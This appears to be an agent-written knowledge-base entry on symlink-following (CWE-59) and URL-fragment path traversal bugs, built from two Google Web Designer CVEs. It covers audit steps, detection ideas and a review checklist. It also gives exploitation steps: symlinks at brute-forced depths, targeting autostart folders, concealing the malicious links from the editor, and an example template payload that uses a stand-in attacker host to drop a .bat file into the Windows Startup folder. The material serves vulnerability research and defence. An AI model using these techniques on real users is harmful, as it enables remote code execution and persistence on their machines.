---
agent: vuln
version: 2
updated: '2026-11-06'
last_confirmed: '2026-11-06'
sources: 2
claims: 80
single_source_claims: 50
uncited_claims: 26
confidence: medium
from_proposal: 20261106-090122.json
---

# Symlink Following in File Copy and Archive Extraction Operations (CWE-59)

## When it applies
- Auditing applications that extract archives (ZIP, TAR, RAR) from untrusted sources
- Reviewing file copy operations that process user-supplied directories or archives
- Investigating client-side RCE vulnerabilities in development tools, content creation software, or document processors
- Analyzing preview, export, backup, and template-expansion features that copy user-provided files

## Root cause pattern
Applications copy or extract files to a destination directory, and the destination contains attacker-controlled symbolic links. If the application follows these symlinks during copy/write operations, the attacker can write arbitrary files outside the intended directory. The vulnerability requires three conditions:
1. **Attacker can create symlinks at the destination**: via pre-existing directory, extracted archive, or shared workspace
2. **Destination path is predictable or controllable**: application uses fixed names, derives names from user input, or allows attacker to pre-create directories
3. **Copy operation follows symlinks**: application uses unsafe APIs (cp -r, recursive copy without O_NOFOLLOW, extract without symlink validation) [777d8e27552b949b-vuln]

The Google Web Designer case demonstrates all three: (1) ZIP archive contains symlinks, (2) destination directory name is predictable (`gwd_preview_<parent>`), (3) file copy during preview follows symlinks. [777d8e27552b949b-vuln]

## Investigation path

### Finding vulnerable file operations
1. **Identify file copy and extraction features**: Look for functionality that processes user-supplied archives, directories, or file collections: preview, import, export, backup, restore, template expansion, project creation. [777d8e27552b949b-vuln]
2. **Trace destination path construction**: For each feature, determine how the destination directory is chosen. Is it fixed, derived from user input, or predictable? Check for patterns like `temp_<appname>`, `preview_<filename>`, `export_<timestamp>`. [777d8e27552b949b-vuln]
3. **Check for pre-existing directory reuse**: Does the application delete and recreate the destination directory, or reuse an existing one? Reuse allows attacker to pre-populate with symlinks. [777d8e27552b949b-vuln]
4. **Audit copy/extract implementation**: Search for file copy APIs: `cp`, `fs.copy`, `FileUtils.cp_r`, `shutil.copytree`, `ExtractToDirectory`, `unzip`, `tar -x`. Check if they use safe flags: O_NOFOLLOW, COPYFILE_EXCL, or explicit symlink validation. [777d8e27552b949b-vuln]
5. **Check for implicit file references**: Identify mechanisms that cause files to be copied based on attacker-controlled content: HTML `<link>` tags, CSS `@import`, XML external entities, manifest file references, config file includes. Google Web Designer copied any file referenced in HTML `<link>` tags. [777d8e27552b949b-vuln]

### Building exploitation primitives
6. **Test symlink preservation**: Create a test archive containing symlinks (ZIP with `zip -y`, TAR with default settings). Extract it with the target application and verify whether symlinks are preserved. [777d8e27552b949b-vuln]
7. **Verify symlink following**: Place symlinks in the destination directory (pre-create it if possible) pointing to sensitive locations (autostart directories, config files, script directories). Trigger the copy operation and confirm whether files are written through the symlinks. [777d8e27552b949b-vuln]
8. **Brute-force path traversal depths**: When the victim's username or directory structure is unknown, create symlinks at multiple relative path depths: `../payload`, `../../payload`, `../../../../../payload`. At least one will resolve correctly if the victim extracts the archive within a reasonable depth from a common root like $HOME. [777d8e27552b949b-vuln]
9. **Hide malicious symlinks**: Use features that process files without displaying all content in the UI. Google Web Designer's `<link>` tags appear in code view but not visual editor, hiding malicious references from casual inspection. [777d8e27552b949b-vuln]

### Achieving code execution
10. **Identify platform-specific autostart locations**: On macOS, target `$HOME/Library/LaunchAgents/*.plist` (executes on login). On Linux, target `$HOME/.config/autostart/*.desktop` (freedesktop autostart) or `$HOME/.local/share/applications/*.desktop` + `$HOME/.config/mimeapps.list` (URL handler override). On Windows, target `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\`. [777d8e27552b949b-vuln]
11. **Craft payloads**: Create payload files (plist, desktop entry, LNK) that execute code when triggered by autostart mechanism or user action (clicking a link, opening a file). [777d8e27552b949b-vuln]
12. **Chain symlinks and payloads**: Package symlinks at multiple depths alongside payload files. Reference payloads in the document/project format so the application copies them through symlinks during processing. [777d8e27552b949b-vuln]
13. **Reproduce full chain**: Test end-to-end: distribute malicious archive → victim extracts and opens → application copies files through symlinks → payload lands in autostart location → code executes on next login or user action. [777d8e27552b949b-vuln]

## Related vulnerability patterns

### Path traversal in URL parsing (CVE-2025-4613)
A related but distinct bug class: when applications download remote assets and derive filenames from URLs, path traversal can occur if:
1. **Filename extraction uses naive string operations**: Taking substring after last `/` without stripping URL fragments (#) or query strings (?) [3608c5be22cd0b4a-vuln]
2. **No path sanitization before filesystem operations**: The extracted filename is used directly in file writes without canonicalization or containment checks [3608c5be22cd0b4a-vuln]
3. **Platform-specific path separators**: Backslash traversal (`\..\..\`) works on Windows even when forward slash (`/`) is validated [3608c5be22cd0b4a-vuln]

Google Web Designer's remoteAssets feature extracted filenames from URLs including fragments and query strings, allowing `https://attacker.com/cute_kitty.jpg#/..\..\..\Startup\payload.bat` to write to Windows Startup folder. [3608c5be22cd0b4a-vuln]

**Investigation path for URL-parsing path traversal**:
1. Identify file download/import features that accept arbitrary URLs in config/metadata [3608c5be22cd0b4a-vuln]
2. Trace how destination filenames are derived - look for substring operations after last path separator [3608c5be22cd0b4a-vuln]
3. Test with URL fragments containing path traversal: `https://host/file.jpg#/../../../target`, query strings: `https://host/file.jpg?../../target`, and platform-specific separators [3608c5be22cd0b4a-vuln]
4. On Windows, test backslash traversal even if forward slash is blocked [3608c5be22cd0b4a-vuln]
5. Map autostart locations for the target OS to turn arbitrary file write into code execution [3608c5be22cd0b4a-vuln]

## Variant hypotheses
- **Other archive-processing features in the same application**: If preview is vulnerable, check import, export, template loading, project creation, and backup restore. [777d8e27552b949b-vuln]
- **Sibling applications from the same vendor**: Developers often reuse file-handling code across products. If one tool has symlink-following bugs, check other tools in the same suite. [777d8e27552b949b-vuln]
- **Other creative and development tools**: Check IDEs (VSCode, IntelliJ), content creation tools (video editors, 3D modeling software), design tools (Figma desktop, Sketch), and document processors that handle user-provided archives or project files. [777d8e27552b949b-vuln]
- **Backup and sync applications**: Backup tools, cloud sync clients, and version control integrations that extract or copy user-supplied archives are high-value targets. [777d8e27552b949b-vuln]
- **Archive viewers and extractors**: Any application that opens ZIP/TAR/RAR files and allows "extract to folder" or "preview" is a candidate. [777d8e27552b949b-vuln]
- **Template/config parsers with remote asset downloads**: When URL parsing determines filenames for downloaded resources, check for fragment/query string inclusion and platform-specific path separator handling. [3608c5be22cd0b4a-vuln]
- **Cross-platform applications**: Test path traversal with both forward slashes and backslashes; OS path separator requirements can create Windows-only or Unix-only vulnerabilities. [3608c5be22cd0b4a-vuln]

## Detection ideas
- **Filesystem monitoring**: Alert on symbolic link creation in application working directories or temp directories, especially links that traverse upward multiple levels (`../../../../../`). [777d8e27552b949b-vuln]
- **Write-outside-bounds detection**: Monitor file writes by applications for writes outside their intended directory hierarchy, especially to autostart locations (LaunchAgents, .config/autostart, Startup folder). [777d8e27552b949b-vuln, 3608c5be22cd0b4a-vuln]
- **Archive content inspection**: Scan extracted archives for symbolic links before processing. Alert on symlinks that point outside the archive's root directory. [777d8e27552b949b-vuln]
- **Behavioral detection**: Track applications that extract archives or copy directories and immediately create files in sensitive locations (autostart, URL handlers, shell rc files). [777d8e27552b949b-vuln, 3608c5be22cd0b4a-vuln]
- **Network monitoring for remote asset downloads**: Monitor network connections from desktop applications to non-vendor domains, especially when followed by file writes to system directories. [3608c5be22cd0b4a-vuln]
- **URL fragment/query string anomaly detection**: Alert on metadata files (JSON, XML, config) containing URLs with path-like structures in fragments or query strings (e.g., `#/../../../`, `?../../`). [3608c5be22cd0b4a-vuln]

## Pitfalls
- **"Requires social engineering" is not a dismissal**: If exploitation requires the victim to open a malicious file or archive, it's still a critical vulnerability when successful exploitation yields code execution. One-click RCE via file open is a common attack vector. [777d8e27552b949b-vuln, 3608c5be22cd0b4a-vuln]
- **Windows symlink creation policies**: On Windows, creating symlinks requires elevated privileges by default, which can prevent exploitation. However, archives created on Unix systems may still contain symlinks that Windows applications follow during extraction. Test on actual Windows systems to confirm exploitability. [777d8e27552b949b-vuln]
- **Not all symlinks are exploitable**: Symlinks to files that the application doesn't write to, or writes with safe content, may not be exploitable. Focus on symlinks that can be reached by file copy operations triggered by user actions. [777d8e27552b949b-vuln]
- **Timing matters for autostart exploitation**: macOS LaunchAgents execute on next login, not immediately. Linux freedesktop autostart executes on next desktop session start. URL handler hijacking executes when the user clicks a link. Plan exploitation timing accordingly. [777d8e27552b949b-vuln]
- **Filename filtering is insufficient**: Filtering path traversal sequences (`../`) doesn't protect against URL fragments or query strings that become part of the filename. Use canonicalization plus containment checks instead. [3608c5be22cd0b4a-vuln]

## Code review checklist
When auditing file copy and extraction operations:
1. Identify all features that extract archives or copy directories from user input
2. Trace destination path construction: is it predictable or controllable?
3. Check if destination directories are deleted before use or reused
4. Verify that copy/extract APIs use safe flags: O_NOFOLLOW, COPYFILE_EXCL, explicit symlink checks
5. Enumerate implicit file reference mechanisms (HTML tags, XML includes, manifest files)
6. Test with archives containing symlinks at multiple path traversal depths
7. Verify that writes to symlink targets are blocked or at least logged
8. For URL-based downloads, check how filenames are extracted - look for substring operations that don't strip fragments/query strings
9. Test path traversal with both forward slashes and backslashes on Windows
10. Verify URL parsing uses proper libraries, not naive string operations

## Real-world examples

### Google Web Designer preview symlink following (CVE-2025-1079)
Google Web Designer's preview functionality copied ad source files to a predictable directory `gwd_preview_<parent_name>` before launching a local web server. The application followed symbolic links in this directory during copy operations. Attackers distributed malicious ZIP packages containing:
- `gwd_preview_evil_ad/` directory pre-populated with symlinks at depths 0-6 pointing to LaunchAgents (macOS) or .local/share/applications (Linux)
- Payload files (plist, desktop entries) referenced in ad HTML via `<link>` tags
- When the victim opened the ad and clicked Preview, Google Web Designer copied payload files through symlinks to autostart locations, achieving RCE on next login or link click [777d8e27552b949b-vuln]

**Attack surface**: Any context where a victim downloads and opens a malicious ad template or project file—often distributed via "premium templates" on design forums or shared via collaboration tools. [777d8e27552b949b-vuln]

**Exploitation**: One-click RCE (open file + click Preview button) achieving persistence via autostart mechanisms. macOS: LaunchAgent executes on next login. Linux: URL handler hijack executes when victim clicks any http/https link (including Google Web Designer's own Sign In button). [777d8e27552b949b-vuln]

### Google Web Designer remoteAssets path traversal (CVE-2025-4613)
Google Web Designer templates could specify remote assets in JSON metadata. The application extracted filenames from URLs by taking the substring after the last forward slash, including URL fragments and query strings, without sanitization. On Windows, backslash traversal sequences in the fragment allowed arbitrary file write:
- Template metadata: `{"remoteAssets": ["https://attacker.com/cute_kitty.jpg#/..\\..\\..\\..\\..\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\payload.bat"]}`
- Opening or using the template triggered download with path traversal, writing payload to Startup folder
- Code execution on next user login [3608c5be22cd0b4a-vuln]

**Attack surface**: Malicious templates distributed via ad template marketplaces, shared projects, or malvertising campaigns. [3608c5be22cd0b4a-vuln]

**Exploitation**: One-click RCE (open or use malicious template) achieving persistence via Windows Startup folder. Execution on next login without further user interaction. [3608c5be22cd0b4a-vuln]

## Takeaways
- When auditing file copy operations, always check: (1) is destination path predictable or controllable? (2) are pre-existing directories reused? (3) are symlinks followed during copy? All three conditions together often yield arbitrary file write. [777d8e27552b949b-vuln]
- Look for implicit file reference mechanisms that process attacker-controlled content: any tag/directive in a document format that causes the application to copy, include, or process files. HTML `<link>` tags, CSS `@import`, XML external entities, config file includes are all candidates. [777d8e27552b949b-vuln]
- For client-side RCE exploits where victim's username is unknown, brute-force relative path traversal depths (`../payload`, `../../payload`, `../../../../../payload`) is effective when victims extract archives within bounded depth from $HOME. [777d8e27552b949b-vuln]
- Platform-specific autostart mechanisms reachable from unprivileged user context are high-value RCE targets: macOS LaunchAgents, Linux XDG autostart and freedesktop URL handlers, Windows Startup folder. Audit code that writes to these locations. [777d8e27552b949b-vuln, 3608c5be22cd0b4a-vuln]
- To find variants: grep for directory copy operations (`cp -r`, `fs.copy`, `FileUtils.cp_r`, recursive copy APIs) and check whether destination paths are validated, symlinks are resolved before use (`realpath`, `readlink`), and safe APIs are used (O_NOFOLLOW, COPYFILE_EXCL). [777d8e27552b949b-vuln]
- CWE-59 findings are sometimes dismissed as "intended behavior" or "requires social engineering"—be prepared to argue impact: if exploitation yields full code execution, severity justifies a fix even if attack requires user interaction. [777d8e27552b949b-vuln]
- When performing variant analysis for symlink-following bugs, prioritize features that: (1) extract or copy user-provided archives/directories, (2) use predictable intermediate directories, (3) process untrusted file references in markup or config. Preview, export, backup, and template-expansion features fit this pattern. [777d8e27552b949b-vuln]
- When auditing URL-based file downloads, check how destination filenames are derived - look for substring operations after the last path separator that don't strip fragments (#) or query strings (?). [3608c5be22cd0b4a-vuln]
- URL parsing vulnerabilities frequently arise from naive string operations (substring after last /) instead of proper URL parsing libraries that handle fragments and query parameters. [3608c5be22cd0b4a-vuln]
- In cross-platform applications, test path traversal with both forward slashes and backslashes; OS path separator requirements can make Windows-only vulnerabilities. [3608c5be22cd0b4a-vuln]
- Template/config file parsers that fetch remote resources are high-value targets - combine arbitrary host control + filename control + path traversal for file write primitives. [3608c5be22cd0b4a-vuln]
- Arbitrary file write + knowledge of OS autostart locations = reliable RCE without user interaction after initial trigger; always map out persistence mechanisms for the target OS when you have file write. [3608c5be22cd0b4a-vuln]

## Open questions
- What is the prevalence of symlink-following bugs in file copy operations across popular applications?
- Are there automated tools to detect symlink-following vulnerabilities in compiled applications?
- How effective are modern operating systems' symlink creation restrictions at preventing exploitation?
- What other implicit file reference mechanisms (beyond HTML `<link>`) are commonly exploitable in document processors?
- Did the Google Web Designer fix validate symlinks, use safe copy APIs, or change the destination directory strategy?
- Are there other URL-parsing contexts beyond template asset downloads where fragments/query strings become filenames?

## Sources
- 777d8e27552b949b-vuln: https://balintmagyar.com/articles/google-web-designer-symlink-client-side-rce-cve-2025-1079 (CVE-2025-1079: Google Web Designer symlink following in preview, arbitrary file write to autostart locations, client-side RCE on macOS and Linux)
- 3608c5be22cd0b4a-vuln: https://balintmagyar.com/articles/google-web-designer-path-traversal-client-side-rce-cve-2025-4613 (CVE-2025-4613: Google Web Designer remoteAssets URL fragment path traversal, arbitrary file write to Windows Startup folder, client-side RCE on Windows)
